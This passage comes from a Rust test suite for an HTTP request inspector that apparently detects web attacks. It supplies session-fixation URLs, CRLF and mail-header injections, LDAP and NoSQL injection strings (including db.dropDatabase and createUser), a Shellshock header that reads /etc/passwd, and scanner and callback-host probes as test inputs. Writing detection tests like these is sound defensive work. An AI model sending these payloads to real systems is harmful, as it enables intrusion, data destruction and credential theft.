                body: b"",
            })
            .findings
            .iter()
            .any(|f| f.class == SessionFixation && f.score >= 7.0)
        };
        assert!(run(None));
        assert!(run(Some("http://attacker.example.net/x")));
        assert!(!run(Some("https://shop.example.com/cart")));
    }

    /// What the victim's browser does with an attacker's link, form or frame is a
    /// navigation: flagged with any fetch metadata, and without any (older browsers).
    /// A page's own script or subresource carrying its `sessionId` (analytics beacons,
    /// API calls, pixels) is not, whichever site it goes to.
    #[test]
    fn session_fixation_is_a_navigation_not_a_script_or_subresource_request() {
        let w = Inspector::new();
        let flagged = |url: &str, fetch: &[(&str, &str)], ct: Option<&str>, body: &str| {
            let mut headers = vec![
                ("Host".to_string(), "shop.example.com".to_string()),
                (
                    "Referer".to_string(),
                    "https://news.example.org/".to_string(),
                ),
            ];
            headers.extend(fetch.iter().map(|(k, v)| (k.to_string(), v.to_string())));
            w.inspect(&HttpRequest {
                path_and_query: url,
                headers: &headers,
                content_type: ct,
                body: body.as_bytes(),
            })
            .findings
            .iter()
            .any(|f| f.class == SessionFixation && f.score >= 7.0)
        };
        let meta = |site, mode, dest| -> Vec<(&str, &str)> {
            vec![
                ("Sec-Fetch-Site", site),
                ("Sec-Fetch-Mode", mode),
                ("Sec-Fetch-Dest", dest),
            ]
        };
        let form = Some("application/x-www-form-urlencoded");
        let login = "sessionid=4F2A9C1D&user=a";
        // the attack: a link, an auto-submitted form, a frame, an embedded object
        for (fetch, url, ct, body) in [
            (
                meta("cross-site", "navigate", "document"),
                "/login?JSESSIONID=4F2A9C1D",
                None,
                "",
            ),
            (
                meta("none", "navigate", "document"),
                "/login?sessionid=4F2A9C1D",
                None,
                "",
            ),
            (
                meta("cross-site", "navigate", "iframe"),
                "/app?session_id=4F2A9C1D",
                None,
                "",
            ),
            (
                meta("cross-site", "navigate", "document"),
                "/login",
                form,
                login,
            ),
            (
                meta("cross-site", "no-cors", "object"),
                "/app?PHPSESSID=4F2A9C1D",
                None,
                "",
            ),
            (
                meta("cross-site", "no-cors", "fencedframe"),
                "/app?PHPSESSID=4F2A9C1D",
                None,
                "",
            ),
            (
                meta("cross-site", "nested-navigate", "iframe"),
                "/app?sessionid=1",
                None,
                "",
            ),
            (
                meta("cross-site", "websocket", "websocket"),
                "/ws?sessionid=1",
                None,
                "",
            ),
            // no fetch metadata (older browsers), or only part of it
            (vec![], "/login?session-id=4F2A9C1D", None, ""),
            (vec![], "/login", form, login),
            (
                vec![("Sec-Fetch-Mode", "cors")],
                "/login?sessionid=4F2A9C1D",
                None,
                "",
            ),
            (
                vec![("Sec-Fetch-Dest", "image")],
                "/login?sessionid=4F2A9C1D",
                None,
                "",
            ),
        ] {
            assert!(flagged(url, &fetch, ct, body), "{url} {fetch:?}");
        }
        // a page's own script or subresource, same site or not (shapes from recorded
        // browsing: an A/B-testing delivery call, a pixel, a fraud-check script, an
        // events API, a text/plain beacon)
        for (fetch, url, ct, body) in [
            (
                meta("cross-site", "cors", "empty"),
                "/rest/v1/delivery?client=shop&sessionId=6f1c0e2a9b7d4c3e8a5f1b2c3d4e5f60&version=2.6.1",
                Some("text/plain"),
                "{\"context\":{\"channel\":\"web\"}}",
            ),
            (
                meta("same-site", "no-cors", "image"),
                "/v1/rb?sessionid=8d2e6f40-11aa-4c3b-9e77-0a1b2c3d4e5f&t=1712345678",
                None,
                "",
            ),
            (
                meta("cross-site", "no-cors", "script"),
                "/fp/tags.js?org_id=abc123&session_id=c7a9e0d1b2f34a5b",
                None,
                "",
            ),
            (
                meta("same-origin", "cors", "empty"),
                "/api/events",
                Some("application/json"),
                "{\"session_id\":\"c7a9e0d1b2f34a5b\",\"event\":\"view\"}",
            ),
            (
                meta("cross-site", "no-cors", "empty"),
                "/collect",
                Some("text/plain;charset=UTF-8"),
                "session_id=c7a9e0d1b2f34a5b&event=scroll",
            ),
        ] {
            assert!(!flagged(url, &fetch, ct, body), "{url} {fetch:?}");
        }
    }

    /// Lines appended to a one-line value (response splitting, mail commands) block
    /// wherever the value sits, also base64-encoded; messages with line breaks don't.
    #[test]
    fn crlf_and_mail_injection_through_a_request() {
        let w = Inspector::new();
        let top = |path: &str, ct: Option<&str>, body: &[u8]| {
            w.inspect(&HttpRequest {
                path_and_query: path,
                headers: &[],
                content_type: ct,
                body,
            })
            .top()
            .map(|f| (f.class.as_str(), f.score))
        };
        for (path, ct, body, class) in [
            (
                "/%0d%0aSet-Cookie:sid=attacker",
                None,
                &b""[..],
                "crlf_injection",
            ),
            ("/a%E5%98%8DSet-Cookie:sid=1", None, b"", "crlf_injection"),
            (
                "/r?next=/home%0D%0ALocation:%20//evil.example",
                None,
                b"",
                "crlf_injection",
            ),
            // base64 of "\r\nV1 CAPABILITY\r\nV2 FETCH 1:*"
            (
                "/?box=DQpWMSBDQVBBQklMSVRZDQpWMiBGRVRDSCAxOio",
                None,
                b"",
                "mail_injection",
            ),
            (
                "/contact",
                Some("application/x-www-form-urlencoded"),
                b"email=a%40example.com%0D%0ARCPT+TO%3A%3Cvictim%40example.net%3E&msg=hi",
                "mail_injection",
            ),
            (
                "/contact",
                Some("application/json"),
                br#"{"subject": "Hello\nBcc: list@example.net"}"#,
                "mail_injection",
            ),
        ] {
            let found = top(path, ct, body);
            assert!(
                found.is_some_and(|(c, s)| c == class && s >= 7.0),
                "{path} {found:?}"
            );
        }
        let message = br#"{"message": "Hi Anna,\r\n\r\nThanks for the data.\r\nTo: the team\r\nFrom: Bob <bob@example.com>\r\n\r\nBest regards,\r\nBob", "address": "Bob Smith\n12 High Street\nLondon"}"#;
        let found = top("/contact", Some("application/json"), message);
        assert!(found.is_none_or(|(_, s)| s < 7.0), "{found:?}");
        // a line break in a JSON key is one line: read strictly even when the same text
        // was already inspected clean as a value
        let body = br#"{"a": "x\nLocation: /evil", "x\nLocation: /evil": 1}"#;
        let found = top("/api", Some("application/json"), body);
        assert!(
            found.is_some_and(|(c, s)| c == "crlf_injection" && s >= 7.0),
            "{found:?}"
        );
    }

    /// LDAP filter injection in parameters, cookies, JSON and base64; a valid filter as an
    /// admin console's setting and user agents full of parentheses are not blocked.
    #[test]
    fn ldap_injection_through_a_request() {
        let w = Inspector::new();
        let max = |path: &str, headers: &[(String, String)], body: &[u8]| {
            let r = w.inspect(&HttpRequest {
                path_and_query: path,
                headers,
                content_type: Some("application/json"),
                body,
            });
            r.top().map(|f| (f.class, f.score))
        };
        let ldap = |found: Option<(AttackClass, f64)>| {
            found.is_some_and(|(c, s)| c == LdapInjection && s >= 7.0)
        };
        assert!(ldap(max("/login?user=admin)(%7C(uid%3D*", &[], b"")));
        // base64 of "*(|(objectclass=*))"
        assert!(ldap(max("/q?f=Kih8KG9iamVjdGNsYXNzPSopKQ", &[], b"")));
        assert!(ldap(max("/login", &[], br#"{"user": "*)(objectClass=*"}"#)));
        let cookie = vec![("Cookie".to_string(), "sid=x)(uid=*".to_string())];
        assert!(ldap(max("/", &cookie, b"")));
        let setting = br#"{"usersFilter": "(&(objectCategory=person)(memberOf:1.2.840.113556.1.4.1941:=cn=staff,dc=example,dc=com))"}"#;
        assert!(max("/admin/ldap", &[], setting).is_none_or(|(_, s)| s < 7.0));
        let ua = vec![(
            "User-Agent".to_string(),
            "Mozilla/5.0 (Linux; Android 14; Pixel 8)(x=1) AppleWebKit/537.36".to_string(),
        )];
        assert!(max("/", &ua, b"").is_none());
    }

    /// Mongo operators in JavaScript syntax, Mongo shell writes and clock-waiting loops;
    /// `$`-keys of JSON Schema and analytics, other database clients called `db` and
    /// ordinary loops are not NoSQL injection.
    #[test]
    fn nosql_operator_keys_shell_calls_and_busy_waits() {
        let w = Inspector::new();
        let nosql = |v: &str| {
            w.inspect_value("query:q", v, true).map_or(0.0, |f| {
                if f.class == NoSqlInjection {
                    f.score
                } else {
                    0.0
                }
            })
        };
        for v in [
            "', $or: [ {}, { 'a':'a",
            "{ $ne: 1 }",
            "{$gt: ''}",
            "x', '$regex': '.*",
            "db.injection.insert({success:1});",
            "db.users.insertMany([{a:1}])",
            "db.users.update({}, {$set: {admin: true}})",
            "db.getCollection('users').remove({})",
            "db.dropDatabase()",
            "1;db.getSiblingDB('admin').createUser({user:'x'})",
            "';it=new%20Date();do{pt=new%20Date();}while(pt-it<5000);",
            ";var date = new Date(); do{curDate = new Date();}while(curDate-date",
            "0;var s=Date.now();while(Date.now()-s<5000){}",
        ] {
            assert!(
                nosql(v) >= 7.0,
                "{v}: {:?}",
                w.inspect_value("query:q", v, true)
            );
        }
        for v in [
            "Price: $10 - $20",
            "use the $or operator to combine conditions",
            "Total $in: euros",
            "db.session.remove()",
            "db.session.delete(user)",
            "db.User.update({ name: 'x' }, { where: { id: 1 } })",
            "await db.user.update({ where: { id }, data: { name } })",
            "db.users.find({ age: 30 })",
            "do { i++; } while (i < 10);",
            "while (queue.length) { next(); }",
            "Pick a new date (soon). While (as noted) we wait",
            "const now = new Date(); if (now > deadline) stop();",
        ] {
            assert!(
                nosql(v) < 7.0,
                "{v}: {:?}",
                w.inspect_value("query:q", v, true)
            );
        }
        let schema = br##"{"$schema": "https://json-schema.org/draft/2020-12/schema", "$id": "x", "$ref": "#/$defs/user", "$defs": {"user": {"$comment": "a"}}, "event": {"$set": {"plan": "pro"}, "$browser": "Firefox", "$current_url": "https://example.com/"}}"##;
        let r = w.inspect(&HttpRequest {
            path_and_query: "/api/track",
            headers: &[],
            content_type: Some("application/json"),
            body: schema,
        });
        assert!(r.findings.is_empty(), "{:?}", r.findings);
    }

    /// A scanner's own User-Agent and an out-of-band callback host are flagged; browsers,
    /// apps and the HTTP libraries of integrations are not, and a scanner name elsewhere
    /// (a query, another header) is no finding.
    #[test]
    fn scanner_user_agents_and_callback_hosts() {
        let w = Inspector::new();
        let top = |path: &str, ua: &str| {
            let headers = vec![("User-Agent".to_string(), ua.to_string())];
            w.inspect(&HttpRequest {
                path_and_query: path,
                headers: &headers,
                content_type: None,
                body: b"",
            })
            .top()
            .map(|f| (f.class, f.score, f.location.clone()))
        };
        for ua in [
            "sqlmap/1.8.2#stable (https://sqlmap.org)",
            "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
            "Mozilla/5.0 [en] (X11, U; OpenVAS-VT 23.1.0)",
            "Fuzz Faster U Fool v2.1.0",
            "Mozilla/5.0 (Windows NT 10.0) Chrome/120.0 root@c59e3crp82ke7bcnedq0cfjqdpeyyyyyn.oast.fun",
        ] {
            let found = top("/", ua);
            assert!(
                found.as_ref().is_some_and(|(c, s, l)| *c == Scanner
                    && *s >= 7.0
                    && l == "header:user-agent"),
                "{ua}: {found:?}"
            );
        }
        let probe = top(
            "/fetch?url=http://lmb1ikpej3yys0gqft8lxewm2d89w5qtgh840sp.oastify.com/x",
            "Mozilla/5.0",
        );
        assert!(probe.is_some_and(|(c, s, _)| c == Scanner && s >= 7.0));
        for ua in [
            "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Mobile Safari/537.36",
            "curl/8.5.0",
            "python-requests/2.32.3",
            "okhttp/4.12.0",
            "Dart/3.4 (dart:io)",
            "Go-http-client/2.0",
            "Stripe/1.0 (+https://stripe.com/docs/webhooks)",
        ] {
            assert!(top("/", ua).is_none(), "{ua}");
        }
        // a scanner's name in a search, a short or unrelated host: no finding
        assert!(top("/search?q=sqlmap+tutorial+nmap", "Mozilla/5.0").is_none());
        assert!(top("/dl?f=scripts/interact.sh&h=abc.oast.fun", "Mozilla/5.0").is_none());
    }

    #[test]
    fn other_headers_only_checked_for_jndi() {
        let w = Inspector::new();
        let headers = vec![(
            "Accept".to_string(),
            "text/html,*/*;q=0.8' or '1'='1".to_string(),
        )];
        let r = w.inspect(&HttpRequest {
            path_and_query: "/",
            headers: &headers,
            content_type: None,
            body: b"",
        });
        assert!(r.findings.is_empty());
        // except Shellshock: a CGI program gets every header as a variable
        let headers = vec![(
            "X-Anything".to_string(),
            "() { :; }; /bin/cat /etc/passwd".to_string(),
        )];
        let r = w.inspect(&HttpRequest {
            path_and_query: "/cgi-bin/status",
            headers: &headers,
            content_type: None,
            body: b"",
        });
        let top = r.top().expect("a finding");
        assert!(top.score >= 7.0, "{:?}", r.findings);
        assert_eq!(top.location, "header:x-anything");
        // a header that merely holds parentheses and braces is not one
        let headers = vec![(
            "X-Note".to_string(),
            "f() { return 1 } and (x) {y}".to_string(),
        )];
        let r = w.inspect(&HttpRequest {
            path_and_query: "/",
            headers: &headers,
            content_type: None,
            body: b"",
        });
        assert!(r.findings.is_empty(), "{:?}", r.findings);
    }
}
